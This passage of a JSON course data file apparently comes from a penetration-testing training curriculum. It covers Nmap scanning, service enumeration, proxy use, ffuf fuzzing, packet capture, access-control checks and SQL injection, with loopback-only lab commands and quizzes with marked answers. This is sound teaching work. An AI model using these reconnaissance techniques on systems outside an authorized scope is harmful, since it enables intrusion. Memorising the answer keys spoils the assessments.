              "expected": "Sorted matching lines up to ten depending on file.",
              "boundary": "Use training evidence; don't overwrite original."
            }
          ],
          "practice": "Write a script that accepts a path, rejects missing input, counts event type and writes to a separate reports directory. Test spaces.",
          "defender": "SOC scripts must not report success after upstream parser failure. Preserve errors and malformed counts.",
          "quiz": {
            "question": "What does set -o pipefail improve?",
            "choices": [
              "Installs Bash",
              "Earlier pipeline failure affects status",
              "Deletes temp files",
              "Runs root"
            ],
            "correct": 1,
            "explanation": "pipefail changes pipeline status aggregation."
          }
        },
        {
          "id": "text-tools-evidence",
          "title": "grep, awk, find, jq and evidence manifests",
          "theory": "grep searches text; awk handles records/fields; find walks trees; jq parses JSON; sort orders and uniq groups adjacent values. Use format-aware parsers. Document delimiters, encoding, timezone and assumptions.",
          "deepDive": "sha256sum computes evidence digest; sha256sum -c checks manifest. Manifest itself must be trusted. Keep originals read-only and derived output separate. Avoid recursive destructive actions on system paths.",
          "workflow": "Search copied logs with line numbers, count by account, hash input before/after and write report separately.",
          "commands": [
            {
              "command": "grep -n -i 'failed' labs/python/sample_auth.log; sha256sum labs/python/sample_auth.log",
              "environment": "Kali native terminal at repo root",
              "purpose": "Find failure markers and calculate digest for training fixture.",
              "options": [
                "-n line numbers",
                "-i ignore case",
                "sha256sum digest"
              ],
              "expected": "Matching lines and digest.",
              "boundary": "Training or authorized evidence only."
            }
          ],
          "practice": "Create shell summary with input count, match count, malformed count and source hash. Document parser assumptions and no-overwrite behaviour.",
          "defender": "Defenders need reproducible parsers; attackers may manipulate logs, so consider rotation/clock skew.",
          "quiz": {
            "question": "Why write derived analysis separately?",
            "choices": [
              "Faster",
              "Preserves source for independent review",
              "Encrypts evidence",
              "Hides errors"
            ],
            "correct": 1,
            "explanation": "Preserving source supports integrity/reproducibility."
          }
        }
      ],
      "assessment": {
        "question": "How should Bash handle pathnames containing spaces?",
        "choices": [
          "Unquoted variables",
          "Quote expansions and preserve argument boundaries",
          "Delete spaces",
          "Run root"
        ],
        "correct": 1,
        "explanation": "Quoting prevents word splitting and glob expansion."
      },
      "deliverable": "Tested shell triage script and hash record."
    },
    {
      "id": "pentest-methodology",
      "path": "pentest",
      "title": "Penetration testing methodology and rules of engagement",
      "level": "Fundamental",
      "duration": "5–7 h",
      "summary": "Plan an authorized assessment from pre-engagement through discovery, validation, impact testing, reporting and retest.",
      "prerequisites": [
        "security-foundations",
        "networking-foundations"
      ],
      "tools": [
        "PTES",
        "NIST SP 800-115",
        "OWASP WSTG"
      ],
      "sections": [
        {
          "id": "pre-engagement-scope",
          "title": "Pre-engagement and target scope",
          "theory": "A professional assessment starts with business objective and authorization. Identify owners, assets, data sensitivity, environment, test accounts, source IP, dates, exclusions and escalation contact. Third-party systems must be explicitly included.",
          "deepDive": "Rules of engagement define methods, rate, credential use, social engineering, DoS prohibition, persistence limits, data access, evidence retention and emergency stop. Out-of-scope discovery requires stopping and requesting written clarification.",
          "workflow": "Prepare scope table for local lab, state permitted method/route, test window, rate ceiling, exclusions and stop condition.",
          "commands": [
            {
              "command": "curl --fail --silent --show-error http://127.0.0.1:8088/ -o /dev/null",
              "environment": "Kali terminal → local web lab",
              "purpose": "Verify approved local target.",
              "options": [
                "--fail fail on HTTP errors",
                "--silent suppress progress",
                "--show-error show errors",
                "-o /dev/null discard body"
              ],
              "expected": "Success when local lab responds.",
              "boundary": "Loopback only; never substitute a public/LAN target."
            }
          ],
          "practice": "Write rules-of-engagement page with owner, target, source, methods, rate, data limit and stop-work rule.",
          "defender": "SOC receives expected test time/source, but independently validates telemetry.",
          "quiz": {
            "question": "What when a discovered host is out of scope?",
            "choices": [
              "Probe carefully",
              "Stop and request written permission",
              "Assume owner",
              "Run safe scripts"
            ],
            "correct": 1,
            "explanation": "No technical condition grants permission."
          }
        },
        {
          "id": "evidence-reporting",
          "title": "Assessment phases and reproducible evidence",
          "theory": "Assessment phases include planning, information gathering, threat modelling, vulnerability analysis, controlled validation, approved impact assessment, reporting and retest. Scanner results are leads; findings require verified preconditions, security impact and reproducible evidence.",
          "deepDive": "Record operator, source, target, timestamp/timezone, tool/version, exact command/request, result, evidence path and sensitivity. Preserve original output, hash where useful, separate facts from inference and avoid unrelated personal data.",
          "workflow": "Create scope/raw/requests/findings/retest folders. Record tool versions. Save original Nmap XML/human output and sanitize tokens.",
          "commands": [
            {
              "command": "mkdir -p ~/cyberquest-engagement/{scope,raw,requests,findings,retest}; nmap --version | head -n 2",
              "environment": "Kali terminal",
              "purpose": "Create evidence folders and record Nmap version.",
              "options": [
                "mkdir -p create folders",
                "brace expansion creates five folders",
                "--version prints build/version",
                "head -n 2 limits output"
              ],
              "expected": "Folder tree and Nmap version.",
              "boundary": "Never commit secrets or customer data."
            }
          ],
          "practice": "Create evidence register with ID/source/time/method/hash/sensitivity/reviewer. Ask peer to reproduce one finding.",
          "defender": "SOC notes need same raw source and query/time discipline.",
          "quiz": {
            "question": "Why preserve original tool output?",
            "choices": [
              "Avoid writing report",
              "Make observations reproducible and independently reviewable",
              "Maximize file size",
              "Screenshots sufficient"
            ],
            "correct": 1,
            "explanation": "Original output enables verification."
          }
        }
      ],
      "assessment": {
        "question": "Which workflow is professional?",
        "choices": [
          "Exploit before scope",
          "Authorize, plan, discover, validate, document and retest",
          "Scan everything",
          "Collect all data"
        ],
        "correct": 1,
        "explanation": "Scope-first workflow reduces risk and improves evidence."
      },
      "deliverable": "Scope pack and evidence register."
    },
    {
      "id": "assessment-setup",
      "path": "pentest",
      "title": "Assessment workstation and isolated lab setup",
      "level": "Fundamental",
      "duration": "4–6 h",
      "summary": "Prepare Kali and isolated targets, install tools in stages and identify where commands really execute.",
      "prerequisites": [
        "linux-admin-ssh",
        "networking-foundations"
      ],
      "tools": [
        "Kali",
        "APT",
        "Nmap",
        "Burp",
        "ffuf",
        "Wireshark",
        "Python venv"
      ],
      "sections": [
        {
          "id": "kali-tool-installation",
          "title": "Kali repositories and tool version management",
          "theory": "Kali has curated tools; installing everything increases attack surface and dependency churn. Install what the next module needs. Record package source and version to make work reproducible.",
          "deepDive": "apt-cache policy shows candidates/origins; dpkg-query shows installed versions. Review package transaction and avoid unknown repositories/install scripts run as root.",
          "workflow": "Inspect candidates for Nmap, ffuf, Burp, SQLMap, Hashcat, Wireshark, Zeek and Suricata. Install only what's needed and record versions.",
          "commands": [
            {
              "command": "apt-cache policy nmap ffuf burpsuite sqlmap hashcat wireshark tshark",
              "environment": "Kali native terminal",
              "purpose": "Inspect package candidates/repository origin.",
              "options": [
                "policy prints installed/candidate version and priority"
              ],
              "expected": "Candidate tables depend on Kali release.",
              "boundary": "Read-only. Do not install every Kali package."
            }
          ],
          "practice": "Create tool inventory with purpose/version/source/privileges/module.",
          "defender": "Defenders also need package provenance and patch awareness.",
          "quiz": {
            "question": "Why install tools in stages?",
            "choices": [
              "Slows system",
              "Reduces unnecessary packages and makes dependencies understandable",
              "Every tool requires root",
              "APT cannot install multiple"
            ],
            "correct": 1,
            "explanation": "Staged installs improve reproducibility."
          }
        },
        {
          "id": "private-target-topology",
          "title": "VM snapshots, isolated networks and execution boundaries",
          "theory": "A container is a real running program; a VM is a real OS. Some learning datasets are synthetic and must be labelled honestly. Browser simulation is not a native shell. Know which machine executes each command and where its network can go.",
          "deepDive": "Use loopback-only services and host-only VM networks. Inspect port publications, bridges, NAT, forwarding, shared folders and container socket mounts. Snapshot before state changes; reset containers or restore guests.",
          "workflow": "Start web lab on loopback. Review Compose config/network. Build private AD lab according to supplied guide. Verify network routes and snapshots.",
          "commands": [
            {
              "command": "ss -ltnp | grep -E '127\\.0\\.0\\.1:(8088|8090)'",
              "environment": "Kali native terminal",
              "purpose": "Check expected local lab services listen on loopback.",
              "options": [
                "-l listening",
                "-t TCP",
                "-n numeric",
                "-p process details",
                "grep -E regex"
              ],
              "expected": "Listener appears when relevant local lab is active.",
              "boundary": "Do not bind vulnerable app to 0.0.0.0 or expose it through router/tunnel."
            }
          ],
          "practice": "Draw Kali/web lab/Linux VM/Windows AD/SOC topology. Label routes and what is isolated.",
          "defender": "SOC must know true source and path of each test.",
          "quiz": {
            "question": "What does VM snapshot provide?",
            "choices": [
              "Permission to scan network",
              "Recoverable guest state before changes",
              "Public IP",
              "Authorization"
            ],
            "correct": 1,
            "explanation": "Snapshot supports guest rollback only."
          }
        }
      ],
      "assessment": {
        "question": "Which target is suitable for beginner web testing?",
        "choices": [
          "Public company website",
          "CyberQuest local loopback lab",
          "Any LAN device",
          "School portal"
        ],
        "correct": 1,
        "explanation": "Use supplied local lab and documented scope."
      },
      "deliverable": "Tool inventory, local health check and topology/snapshot plan."
    },
    {
      "id": "nmap-enumeration",
      "path": "pentest",
      "title": "Network enumeration with Nmap",
      "level": "Easy → Intermediate",
      "duration": "6–9 h",
      "summary": "Discover approved hosts, interpret port states, identify services and preserve scan evidence.",
      "prerequisites": [
        "networking-foundations",
        "assessment-setup"
      ],
      "tools": [
        "Nmap",
        "Wireshark",
        "TShark"
      ],
      "sections": [
        {
          "id": "host-discovery",
          "title": "Host discovery and target selection",
          "theory": "Host discovery identifies addresses apparently reachable from scanner's network position. Results depend on link/routing/firewall/privilege/probe. A host silent to one probe may still be online.",
          "deepDive": "-sn disables port scan and performs host discovery; -n skips reverse DNS; -PE uses ICMP echo; -PR ARP on local Ethernet. Target ranges must come from lab topology; -oA saves output formats.",
          "workflow": "Read target IP from VM settings. Confirm host-only CIDR. Start with one approved host and save outputs.",
          "commands": [
            {
              "command": "nmap -sn -n 127.0.0.1",
              "environment": "Kali terminal → loopback only",
              "purpose": "Demonstrate host discovery without port scan.",
              "options": [
                "-sn host discovery/no port scan",
                "-n skip DNS"
              ],
              "expected": "Loopback reported up.",
              "boundary": "For VM use only verified host-only address. Do not guess subnet."
            }
          ],
          "practice": "Compare discovery with hypervisor IP/neighbor table. Explain why silence doesn't prove absent.",
          "defender": "SOC correlates probes with firewall/network telemetry.",
          "quiz": {
            "question": "What does nmap -sn do?",
            "choices": [
              "Full port scan",
              "Host discovery without port scan",
              "Disable DNS only",
              "Run vulnerability scripts"
            ],
            "correct": 1,
            "explanation": "-sn performs discovery without port scanning."
          }
        },
        {
          "id": "ports-and-version-detection",
          "title": "TCP/UDP port states, service versions and output",
          "theory": "Open means application accepted probe; closed means host responded with no listener; filtered means firewall/loss prevented conclusion. Version detection probes protocol and returns probable service identity.",
          "deepDive": "-sT TCP connect; -sS SYN (raw privilege normally); -sU UDP; -sV service detection; -p ports; -Pn skip discovery; -n skip DNS. These options are not interchangeable.",
          "workflow": "Start local web lab, verify port 8088, scan one port and compare with curl. Save XML.",
          "commands": [
            {
              "command": "nmap -sT -sV -p 8088 -oA ~/cyberquest-engagement/raw/web-lab 127.0.0.1",
              "environment": "Kali terminal → loopback lab only",
              "purpose": "Scan one local TCP port and probe service.",
              "options": [
                "-sT TCP connect",
                "-sV service probe",
                "-p 8088 single port",
                "-oA save normal/XML/grepable"
              ],
              "expected": "8088/tcp should be open if lab runs; product guess varies.",
              "boundary": "Loopback port 8088 only. Do not broaden scope."
            }
          ],
          "practice": "Verify with curl. Record state, product guess, tool version and uncertainty. Never report CVE from banner alone.",
          "defender": "SOC baselines service exposure and detects scan patterns using source/rate/port/window.",
          "quiz": {
            "question": "Difference between -Pn and -n?",
            "choices": [
              "Same",
              "-Pn skips host discovery; -n skips DNS resolution",
              "-Pn disables scanning; -n enables UDP",
              "-Pn enables scripts"
            ],
            "correct": 1,
            "explanation": "-Pn assumes up; -n disables name resolution."
          }
        }
      ],
      "assessment": {
        "question": "Nmap reports open. What does it prove?",
        "choices": [
          "Host compromised",
          "A service accepted a probe from scanner position",
          "SQLi exists",
          "OS Linux"
        ],
        "correct": 1,
        "explanation": "Port state is not a vulnerability finding."
      },
      "deliverable": "Nmap output bundle with XML and independent validation."
    },
    {
      "id": "service-enumeration",
      "path": "pentest",
      "title": "Service enumeration: SSH, DNS, SMB, HTTP and databases",
      "level": "Easy → Medium",
      "duration": "8–12 h",
      "summary": "Identify services through protocol-specific interaction rather than port assumptions.",
      "prerequisites": [
        "nmap-enumeration"
      ],
      "tools": [
        "ssh",
        "dig",
        "curl",
        "openssl",
        "smbclient"
      ],
      "sections": [
        {
          "id": "protocol-footprinting",
          "title": "SSH, DNS, HTTP and TLS fingerprinting",
          "theory": "Services can run on nonstandard ports; proxies and containers alter apparent endpoint. Use client for correct protocol. An HTTP response on high port does not identify backend product.",
          "deepDive": "ssh -vv checks negotiation, dig queries DNS, curl -I requests headers and openssl s_client inspects TLS. Record cert names/expiry, redirects, headers, authentication and protocol. Don't guess credentials.",
          "workflow": "Take an in-scope Nmap result, choose protocol client, collect minimal metadata and compare target-side config.",
          "commands": [
            {
              "command": "curl -sS -D - -o /dev/null http://127.0.0.1:8088/",
              "environment": "Kali terminal → local web lab",
              "purpose": "Inspect HTTP status/headers.",
              "options": [
                "-sS quiet progress but display errors",
                "-D - headers stdout",
                "-o /dev/null discard body"
              ],
              "expected": "Status/headers when app responds.",
              "boundary": "Loopback only. Sanitize session-related headers."
            }
          ],
          "practice": "Build footprint table with protocol/client/version/auth/TLS/evidence/confidence.",
          "defender": "SOC tracks service/certificate baseline and unexpected listener changes.",
          "quiz": {
            "question": "Why isn't banner a confirmed CVE?",
            "choices": [
              "Banners always false",
              "Build/backports/config/reachability and affected conditions need validation",
              "CVE private",
              "Nmap ignores banners"
            ],
            "correct": 1,
            "explanation": "Banner is lead; validate affected conditions."
          }
        },
        {
          "id": "smb-dns-database-boundaries",
          "title": "SMB, DNS records, databases and enumeration boundaries",
          "theory": "SMB supports Windows sharing/domain interactions; DNS supports resolution/service discovery; database listeners expose protocol, not permission to read data. Collect only metadata needed by scope.",
          "deepDive": "A share list doesn't authorize copying. Zone transfer only on lab DNS where allowed. Database handshake checks must not proceed to data access without explicit authorization.",
          "workflow": "Use private AD lab, verify target IP, make low-impact query, record access denied, stop instead of guessing credentials.",
          "commands": [
            {
              "command": "dig @10.77.0.10 cyberquest.test SOA; smbclient -L //10.77.0.10 -N",
              "environment": "Kali terminal → private CyberQuest AD VM",
              "purpose": "Query lab DNS and request anonymous SMB listing.",
              "options": [
                "@10.77.0.10 selects lab DNS server",
                "SOA asks authority record",
                "-L lists SMB shares",
                "-N suppresses password prompt"
              ],
              "expected": "DNS authority and SMB listing/access denied depending on lab.",
              "boundary": "Use only your own isolated lab if IP matches. Never browse unrelated shares."
            }
          ],
          "practice": "Write SMB/DNS note with exact query, output, anonymous-access state and reason no further credentials attempted.",
          "defender": "SOC correlates DNS/SMB/auth with source and host context.",
          "quiz": {
            "question": "Anonymous SMB listing succeeds. What next?",
            "choices": [
              "Copy files",
              "Record exposed metadata and verify approved boundary",
              "Guess passwords",
              "Scan nearby hosts"
            ],
            "correct": 1,
            "explanation": "Listing is evidence; more access needs explicit authorization."
          }
        }
      ],
      "assessment": {
        "question": "Safest service enumeration?",
        "choices": [
          "Guess port and exploit",
          "Use right protocol client and collect in-scope metadata",
          "Default passwords",
          "Copy files"
        ],
        "correct": 1,
        "explanation": "Minimal protocol-aware enumeration provides evidence without scope creep."
      },
      "deliverable": "Verified service inventory."
    },
    {
      "id": "web-proxy",
      "path": "pentest",
      "title": "Web proxy workflows with Burp Suite Community and OWASP ZAP",
      "level": "Easy",
      "duration": "7–10 h",
      "summary": "Intercept/inspect HTTP in isolated browser profile, understand TLS trust and perform controlled request comparisons.",
      "prerequisites": [
        "web-requests-apis",
        "assessment-setup"
      ],
      "tools": [
        "Burp Suite Community",
        "OWASP ZAP",
        "Firefox"
      ],
      "sections": [
        {
          "id": "proxy-and-browser",
          "title": "Proxy architecture, browser isolation and TLS interception",
          "theory": "A proxy sits between browser/app and records requests/responses. HTTPS interception requires CA trust inside a dedicated training browser profile, not personal/work profiles.",
          "deepDive": "Bind listener loopback; scope proxy to local app; import CA only in disposable profile. Close/disable proxy afterward. Never route unrelated browsing through test proxy.",
          "workflow": "Start local app, create Firefox profile, start proxy on loopback, configure browser and confirm only local traffic.",
          "commands": [
            {
              "command": "ss -ltnp | grep -E '127\\.0\\.0\\.1:(8080|8081)'",
              "environment": "Kali terminal",
              "purpose": "Check proxy listener on loopback.",
              "options": [
                "-l listener",
                "-t TCP",
                "-n numeric",
                "-p process detail",
                "grep -E regex"
              ],
              "expected": "Matching listener if proxy active.",
              "boundary": "Do not expose proxy to LAN."
            }
          ],
          "practice": "Capture GET/POST; annotate method/path/headers/cookies/body/status and sanitize tokens.",
          "defender": "SOC traces request across reverse proxy/app/identity; redact tokens.",
          "quiz": {
            "question": "Why dedicated browser profile?",
            "choices": [
              "Makes every request safe",
              "Confines proxy and test CA trust to lab",
              "Disables cookies",
              "Removes login"
            ],
            "correct": 1,
            "explanation": "Separate profile reduces interception/CA risk."
          }
        },
        {
          "id": "repeater-comparisons",
          "title": "Repeater and controlled request comparisons",
          "theory": "Repeater resends requests after a controlled change. Compare anonymous/authenticated, owner/non-owner and valid/invalid input. Status/response length is a clue, not proof; inspect semantics and ownership.",
          "deepDive": "Preserve original, define hypothesis, change one variable and record expected/observed. Stop at minimum proof and sanitize saved requests.",
          "workflow": "Send baseline to Repeater, change one field, compare response and capture minimum evidence.",
          "commands": [
            {
              "command": "curl -sS -D ~/cyberquest-engagement/requests/headers.txt -o ~/cyberquest-engagement/requests/body.html http://127.0.0.1:8088/",
              "environment": "Kali terminal → local web lab",
              "purpose": "Save headers and body separately.",
              "options": [
                "-D header output file",
                "-o body output file",
                "-sS quiet/show errors"
              ],
              "expected": "Two files when service responds.",
              "boundary": "Review for session data; don't publish tokens."
            }
          ],
          "practice": "Perform student/non-owner comparison on /fixed/profile?id=2 and vulnerable /lab/profile?id=2. Document outcomes.",
          "defender": "SOC correlate principal, route, object and response status.",
          "quiz": {
            "question": "What makes comparison useful?",
            "choices": [
              "Change everything",
              "Change one variable and keep others controlled",
              "Only compare length",
              "Delete baseline"
            ],
            "correct": 1,
            "explanation": "One-variable change isolates behaviour."
          }
        }
      ],
      "assessment": {
        "question": "Modified request returns more bytes. What next?",
        "choices": [
          "Report leak",
          "Inspect response, identity and ownership; repeat minimum test",
          "Delete evidence",
          "Assume crash"
        ],
        "correct": 1,
        "explanation": "Response length alone is not proof."
      },
      "deliverable": "Sanitized proxy history and request comparison."
    },
    {
      "id": "web-recon-ffuf",
      "path": "pentest",
      "title": "Web information gathering and content discovery with ffuf",
      "level": "Easy",
      "duration": "5–8 h",
      "summary": "Map routes by passive inspection and bounded active discovery; validate fallback pages and false positives.",
      "prerequisites": [
        "web-proxy"
      ],
      "tools": [
        "ffuf",
        "curl",
        "Firefox DevTools",
        "Burp"
      ],
      "sections": [
        {
          "id": "passive-web-recon",
          "title": "Passive reconnaissance and route mapping",
          "theory": "Recon identifies in-scope hosts, entry points, endpoints, parameters and technologies. Passive inspection uses normal resources; active enumeration sends extra requests and can create load/alerts. Robots.txt is not access control.",
          "deepDive": "Inspect headers, robots, sitemap, JS bundles and browser API calls. Keep third party endpoints out unless scope includes them.",
          "workflow": "Browse local app, inspect DevTools Network, review robots/sitemap and create route inventory.",
          "commands": [
            {
              "command": "for p in /robots.txt /sitemap.xml; do printf '\\n== %s ==\\n' \"$p\"; curl -sS -i \"http://127.0.0.1:8088$p\" | head -n 15; done",
              "environment": "Kali terminal → local web lab",
              "purpose": "Request standard discovery paths with bounded response.",
              "options": [
                "for iterates paths",
                "printf labels request",
                "curl -i shows headers",
                "head -n 15 bounds output"
              ],
              "expected": "Status and bounded response excerpt.",
              "boundary": "Loopback only; no other host without scope."
            }
          ],
          "practice": "Create route map with path/method/auth/content/source/observed-vs-inferred.",
          "defender": "SOC baseline routes/status and investigates bursts.",
          "quiz": {
            "question": "What does robots.txt mean?",
            "choices": [
              "Enforces access control",
              "Crawler preference; does not protect resources",
              "Encrypts routes",
              "Firewall"
            ],
            "correct": 1,
            "explanation": "Application enforces access control."
          }
        },
        {
          "id": "ffuf-rate-filter",
          "title": "Fuzzing, filters, rate and false positives",
          "theory": "Content discovery inserts candidate paths into one in-scope URL. An SPA may return same fallback page to all unknown paths, so HTTP 200 alone doesn't prove route.",
          "deepDive": "ffuf -w wordlist; -u URL with FUZZ; -rate caps requests/sec; -mc selects status; -of/-o output. Use tiny list, low rate and manual validation.",
          "workflow": "Create five candidates, set loopback/FUZZ, rate 5, save JSON, verify results manually.",
          "commands": [
            {
              "command": "printf '%s\\n' lab fixed training robots.txt sitemap.xml > ~/cyberquest-engagement/scope/paths.txt; ffuf -w ~/cyberquest-engagement/scope/paths.txt -u http://127.0.0.1:8088/FUZZ -rate 5 -mc all -of json -o ~/cyberquest-engagement/raw/ffuf.json",
              "environment": "Kali terminal → local web lab",
              "purpose": "Create tiny list and run bounded content discovery.",
              "options": [
                "printf creates five candidates",
                "-w wordlist",
                "-u inserts at FUZZ",
                "-rate 5 caps req/sec",
                "-mc all includes all statuses",
                "-of json format",
                "-o output file"
              ],
              "expected": "Results depend on app routes; validate manually.",
              "boundary": "Only loopback and five-entry list."
            }
          ],
          "practice": "Validate one route as real/fallback/redirect/auth gate and record a false positive.",
          "defender": "SOC detects route probing by source/rate/path/follow-on success.",
          "quiz": {
            "question": "Why can unknown path return 200?",
            "choices": [
              "Always valid",
              "SPA may use same fallback page for unknown routes",
              "ffuf no HTTP",
              "Only APIs 200"
            ],
            "correct": 1,
            "explanation": "Inspect body/type/redirect/semantics."
          }
        }
      ],
      "assessment": {
        "question": "Safest first fuzzing exercise?",
        "choices": [
          "Huge public wordlist",
          "Small list, loopback target, low rate",
          "Unlimited concurrency",
          "Guessed subnet"
        ],
        "correct": 1,
        "explanation": "Keep traffic and target bounded."
      },
      "deliverable": "Validated route inventory and ffuf output."
    },
    {
      "id": "traffic-assessment",
      "path": "pentest",
      "title": "Network traffic analysis for assessors",
      "level": "Medium",
      "duration": "6–9 h",
      "summary": "Capture and interpret own lab traffic; understand packet layers, TCP and TLS limitations.",
      "prerequisites": [
        "networking-foundations",
        "nmap-enumeration"
      ],
      "tools": [
        "tcpdump",
        "Wireshark",
        "TShark"
      ],
      "sections": [
        {
          "id": "capture-planning",
          "title": "Capture points, packet layers and filters",
          "theory": "PCAP records traffic visible at one capture point, not all traffic. Visibility depends on interface, topology, permission, loss, offload, filters and encryption. Record interface, filter, time zone, tool and hash.",
          "deepDive": "tcpdump -i selects interface; -nn disables name/service resolution; -s 0 requests full packets; -w writes; -r reads. Capture filters limit stored packets; display filters only limit shown packets.",
          "workflow": "Generate request to local app, capture TCP/8088, stop with Ctrl+C and inspect in Wireshark.",
          "commands": [
            {
              "command": "sudo tcpdump -i any -nn -s 0 -w ~/cyberquest-engagement/raw/web-lab.pcap 'tcp port 8088'",
              "environment": "Kali terminal → local web lab",
              "purpose": "Capture traffic to loopback lab.",
              "options": [
                "-i any supported interfaces",
                "-nn disable name/service resolution",
                "-s 0 full snap length",
                "-w write file",
                "tcp port 8088 filter"
              ],
              "expected": "Captured/received/dropped packet counts at stop.",
              "boundary": "Only own lab. PCAP may contain cookies/session data."
            }
          ],
          "practice": "Write capture worksheet source/interface/filter/time/hash/loss/protocols/unknowns.",
          "defender": "Blue and red teams must acknowledge capture placement and encryption before negative conclusions.",
          "quiz": {
            "question": "What does tcpdump -r file.pcap do?",
            "choices": [
              "Live capture",
              "Read existing PCAP",
              "Delete packets",
              "Resolve hosts"
            ],
            "correct": 1,
            "explanation": "-r reads saved capture."
          }
        },
        {
          "id": "tcp-tls-analysis",
          "title": "TCP conversations, TLS and TShark",
          "theory": "Wireshark shows packet fields/reassembled conversations; TShark provides repeatable CLI analysis. TCP conversations show endpoints, ports, timing and bytes. TLS handshake may show certificate/protocol, not encrypted body.",
          "deepDive": "TShark -r reads PCAP; -q suppresses packet detail; -z conv,tcp summarises conversations. Correlate packet time with app logs; one source may be incomplete.",
          "workflow": "Read capture, summarise conversations and correlate request timestamp with app log.",
          "commands": [
            {
              "command": "tshark -r ~/cyberquest-engagement/raw/web-lab.pcap -q -z conv,tcp",
              "environment": "Kali terminal",
              "purpose": "Read PCAP and summarise TCP connections.",
              "options": [
                "-r file",
                "-q suppress per-packet",
                "-z conv,tcp TCP summary"
              ],
              "expected": "Conversation table with endpoints/ports/bytes.",
              "boundary": "Offline analysis of capture created by you."
            }
          ],
          "practice": "Annotate one request endpoints/port/state/time and corresponding app log; state unknowns.",
          "defender": "SOC correlates Zeek connection/http and endpoint/application records; encrypted payload is limited.",
          "quiz": {
            "question": "What does TCP summary establish?",
            "choices": [
              "App vulnerable",
              "Observed endpoint/port/traffic metadata in this capture",
              "User behind IP",
              "No packet loss"
            ],
            "correct": 1,
            "explanation": "It describes captured traffic, not identity or vulnerability."
          }
        }
      ],
      "assessment": {
        "question": "Why capture metadata?",
        "choices": [
          "Professional appearance",
          "Explains vantage point/filter/time/loss and reproducibility",
          "Proves safe payload",
          "Replaces app logs"
        ],
        "correct": 1,
        "explanation": "Without context a PCAP is easy to overinterpret."
      },
      "deliverable": "PCAP and cross-layer request timeline."
    },
    {
      "id": "web-auth-access",
      "path": "pentest",
      "title": "Authentication, sessions and broken access control",
      "level": "Medium",
      "duration": "8–12 h",
      "summary": "Assess session lifecycle and object/function authorization using two local training identities and minimum proof.",
      "prerequisites": [
        "web-requests-apis",
        "web-proxy"
      ],
      "tools": [
        "Burp",
        "OWASP WSTG",
        "curl"
      ],
      "sections": [
        {
          "id": "session-lifecycle",
          "title": "Login, reset, MFA and session lifecycle",
          "theory": "Authentication establishes identity. Assess login, reset, MFA recovery, session rotation, logout and expiration. Session tokens are bearer credentials; anyone obtaining one may act as owner until expiry/revocation.",
          "deepDive": "Inspect Secure/HttpOnly/SameSite, rotation and server invalidation. Rate-limit tests are low-volume and restricted to training accounts. Never use real credentials/production forms.",
          "workflow": "Use disclosed local demo accounts. Capture Set-Cookie, inspect attributes, login/logout and verify old token rejected.",
          "commands": [
            {
              "command": "curl -i http://127.0.0.1:8088/training/login",
              "environment": "Kali terminal → local web lab",
              "purpose": "Inspect training login page/headers.",
              "options": [
                "-i includes response headers"
              ],
              "expected": "Local training login page.",
              "boundary": "Local only; demo accounts never reused."
            }
          ],
          "practice": "Create session matrix covering login/reset/MFA/rotation/flags/logout/expiry. Do not store raw tokens.",
          "defender": "SOC monitors failure, success, reset/MFA change, session revocation and source.",
          "quiz": {
            "question": "What should logout do?",
            "choices": [
              "Redirect",
              "Invalidate server-side session",
              "Keep token",
              "Rename cookie"
            ],
            "correct": 1,
            "explanation": "Redirect alone doesn't revoke bearer token."
          }
        },
        {
          "id": "idor-bola",
          "title": "IDOR/BOLA, object ownership and function authorization",
          "theory": "Broken access control allows identity to access objects/functions beyond its permission. IDOR is a client-controlled reference used without proper permission; APIs call related issue BOLA. Random IDs don't replace authorization.",
          "deepDive": "Use two lab identities and records created by them. Compare anonymous, owner and non-owner. Server enforces current principal, object and action on every handler. Don't enumerate unrelated records.",
          "workflow": "Use /fixed/profile?id=2: anonymous 401, student/nonowner 403, actor=admin query still 403, admin permitted 200.",
          "commands": [
            {
              "command": "curl -i 'http://127.0.0.1:8088/fixed/profile?id=2'",
              "environment": "Kali terminal → local web lab",
              "purpose": "Request protected profile without session.",
              "options": [
                "-i includes status/headers",
                "quoted URL preserves query"
              ],
              "expected": "Expected 401 unauthenticated.",
              "boundary": "Only synthetic local records. Never test third-party data."
            }
          ],
          "practice": "Compare /lab/profile vs /fixed/profile using disclosed accounts; document minimum ownership proof and server-side fix.",
          "defender": "SOC captures principal/object/action/route/decision/correlation ID.",
          "quiz": {
            "question": "Primary IDOR/BOLA fix?",
            "choices": [
              "Long random IDs",
              "Server-side authz for principal and object/action",
              "Hide IDs",
              "Block GET"
            ],
            "correct": 1,
            "explanation": "Identifiers select objects; server policy authorizes access."
          }
        }
      ],
      "assessment": {
        "question": "What is professional access-control proof?",
        "choices": [
          "Export many records",
          "Minimal comparison using identities/objects you control",
          "URL screenshot",
          "Scanner label"
        ],
        "correct": 1,
        "explanation": "Controlled test proves security property without unnecessary access."
      },
      "deliverable": "Authentication matrix and minimum object-authorization proof."
    },
    {
      "id": "injection-sqlmap",
      "path": "pentest",
      "title": "SQL injection and SQLMap essentials",
      "level": "Medium",
      "duration": "8–12 h",
      "summary": "Understand SQL injection root cause, parameterized queries and bounded SQLMap testing on local vulnerable route.",
      "prerequisites": [
        "web-auth-access",
        "web-proxy"
      ],
      "tools": [
        "SQLMap",
        "sqlite3",
        "Burp",
        "OWASP WSTG"
      ],
      "sections": [
        {
          "id": "sqli-root-cause",
          "title": "SQL injection: query structure versus input data",
          "theory": "SQL injection occurs when untrusted input changes query structure rather than remaining a data value. It often results from SQL string concatenation. Parameterized queries separate structure from values; DB identity should have least privilege.",
          "deepDive": "Errors, response changes and timing can be evidence but also normal behaviour. Compare vulnerable/fixed routes and inspect app code. Never dump database or access beyond training records.",
          "workflow": "Read lab README, inspect /lab/sql and /fixed/sql, send benign value and compare.",
          "commands": [
            {
              "command": "curl -i 'http://127.0.0.1:8088/lab/sql?q=training'",
              "environment": "Kali terminal → local web lab",
              "purpose": "Send normal search parameter to intentionally vulnerable route.",
              "options": [
                "-i includes status/headers",
                "quoted URL protects query string"
              ],
              "expected": "Response from local synthetic rows.",
              "boundary": "Loopback only; no public app."
            }
          ],
          "practice": "Identify concatenation, explain parameter binding and add regression test proving input remains data.",
          "defender": "SOC correlates parameters/errors/data access; WAF signature alone isn't exploitation.",
          "quiz": {
            "question": "Which control prevents SQL input changing query structure?",
            "choices": [
              "Parameterized queries",
              "Block spaces",
              "Hide errors",
              "Change port"
            ],
            "correct": 0,
            "explanation": "Prepared statements keep SQL syntax separate from user values."
          }
        },
        {
          "id": "sqlmap-workflow",
          "title": "SQLMap purpose, options and boundaries",
